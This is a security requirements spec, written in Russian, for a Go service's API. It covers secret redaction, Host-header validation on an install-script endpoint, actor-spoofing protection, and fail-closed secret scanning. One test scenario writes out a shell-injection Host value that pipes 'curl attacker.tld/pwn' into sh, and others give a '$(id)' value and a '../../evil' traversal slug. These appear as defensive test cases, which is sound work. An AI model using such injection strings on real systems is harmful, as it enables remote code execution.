# Delta Spec: security-and-audit

## ADDED Requirements

### Requirement: Санитизация секретов и URL userinfo в ответах `/api/v1/sources`

Эндпоинты `GET /api/v1/sources` и `POST /api/v1/sources` (`internal/api/routes_sources.go`) MUST рекурсивно санитизировать карту `Source.Config` перед сериализацией HTTP-ответа, не изменяя сохраненную в хранилище конфигурацию источника:
- Любые ключи учетных данных (`pat`, `password`, `passwd`, `token`, `secret`, `api_key`, `apikey`, `private_key`, `authorization`, `cookie`, `credential`, без учета регистра) с непустыми значениями MUST заменяться на `"[REDACTED]"`.
- Любые строковые значения (включая вложенные карты и срезы), представляющие URL с встроенным userinfo (например, `https://<user>:<cred>@<host>/repo.git` или `https://<cred>@<host>/...`), MUST очищаться от userinfo перед возвратом клиенту.

#### Scenario: GET /api/v1/sources маскирует Confluence PAT, пароли и userinfo в URL
- **GIVEN** в хранилище зарегистрирован источник `confluence_dc` с `config.pat`, `config.password`, `config.token`, `config.secret` и URL `https://<user>:<cred>@confluence.example/org/repo.git`
- **WHEN** аутентифицированный клиент вызывает `GET /api/v1/sources`
- **THEN** в ответе все секретные ключи заменены на `"[REDACTED]"`, userinfo удален из URL (`https://confluence.example/org/repo.git`), а несекретные поля (например, `space_key`, `branch`) сохраняются без изменений

#### Scenario: POST /api/v1/sources возвращает санитизированный Config при сохранении реального в store
- **GIVEN** администратор отправляет `POST /api/v1/sources` с `config.pat = "<redacted-credential>"` и `config.url = "https://<user>:<cred>@confluence.example/repo.git"`
- **WHEN** обработчик сохраняет источник и формирует HTTP-ответ `200 OK`
- **THEN** HTTP-ответ не содержит исходное значение `config.pat` и userinfo из URL, при этом в хранилище сохранена исходная конфигурация для фоновых воркеров синхронизации

### Requirement: Защита `GET /install.sh` от Host-header shell injection

Эндпоинт `GET /install.sh` (`cmd/ctx-serve/downloads.go`) MUST валидировать заголовок `req.Host` по строгому allowlist (валидный RFC 3986 hostname, IPv4 или IPv6 в квадратных скобках с опциональным числовым портом `1..65535`) до подстановки `origin` в шаблон shell-скрипта. Любой пустой или содержащий метасимволы оболочки, кавычки, пробелы, `$`, обратные кавычки, `;`, `|`, `&`, `/`, `\`, `@`, `?`, `#` или управляющие символы заголовок `Host` MUST отклоняться со статусом HTTP `400 Bad Request` без генерации скрипта.

#### Scenario: Поддельный Host с shell injection отклоняется с HTTP 400
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с заголовком `Host: evil.local"; curl attacker.tld/pwn | sh; #` или `Host: $(id).local`
- **THEN** сервер отвечает HTTP `400 Bad Request` и не возвращает тело `text/x-shellscript`

#### Scenario: Валидный Host с портом или IPv6 формирует корректный скрипт установки
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с `Host: hub.internal:8080` или `Host: [::1]:8799`
- **THEN** сервер отвечает HTTP `200 OK` и подставляет точный валидированный `ORIGIN` в скрипт

### Requirement: Защита от Actor Spoofing в `POST /api/v1/admissions`

Эндпоинт `POST /api/v1/admissions` (`internal/api/routes_audit.go`) MUST требовать аутентифицированного актора (`401 Unauthorized` при отсутствии) и MUST безусловно перезаписывать `adm.ActorID = actor.ID` из аутентифицированного контекста запроса, полностью игнорируя значение `actor_id`, переданное клиентом в JSON-теле.

#### Scenario: Попытка подмены actor_id в POST /api/v1/admissions перезаписывается серверным актором
- **GIVEN** аутентифицированный участник `dev-1` с ролью `member`
- **WHEN** `dev-1` отправляет `POST /api/v1/admissions` с полем `"actor_id": "admin-1"` в теле запроса
- **THEN** сохраненная запись допуска в хранилище и возвращенный JSON содержат `"actor_id": "dev-1"`

### Requirement: Fail-closed сканирование секретов и валидация URI в `POST /api/v1/repos/register`

Эндпоинт `POST /api/v1/repos/register` (`internal/api/repos_api.go`) MUST сканировать все элементы `RemoteURLs` и полезную нагрузку `ArchitectureJSON` через `deps.Scanner` в режиме fail-closed (`503 Service Unavailable` при `deps.Scanner == nil`, `422 Unprocessable Entity` при обнаружении секретов или встроенных учетных данных в URL) до сохранения записи репозитория. При синхронизации спецификаций `in.Body.Specs` обработчик MUST валидировать каждый сформированный `VikingURI` через `openviking.ValidateResourceURI` и возвращать `422 Unprocessable Entity` при невалидном или traversal-URI до вызова `UpsertMaterial`.

#### Scenario: Секрет в RemoteURLs или ArchitectureJSON блокирует регистрацию репозитория
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с токеном в `remote_urls` или в `architecture_json`
- **THEN** сервер отклоняет запрос с HTTP `422 Unprocessable Entity` и не сохраняет запись репозитория в хранилище

#### Scenario: Невалидный или traversal-URI спецификации отклоняется через ValidateResourceURI
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с `slug = "../../evil"` или `repo_id`, формирующим недопустимый `viking://` URI
- **THEN** проверка `openviking.ValidateResourceURI` отклоняет запрос с HTTP `422 Unprocessable Entity` до вызова `UpsertMaterial`
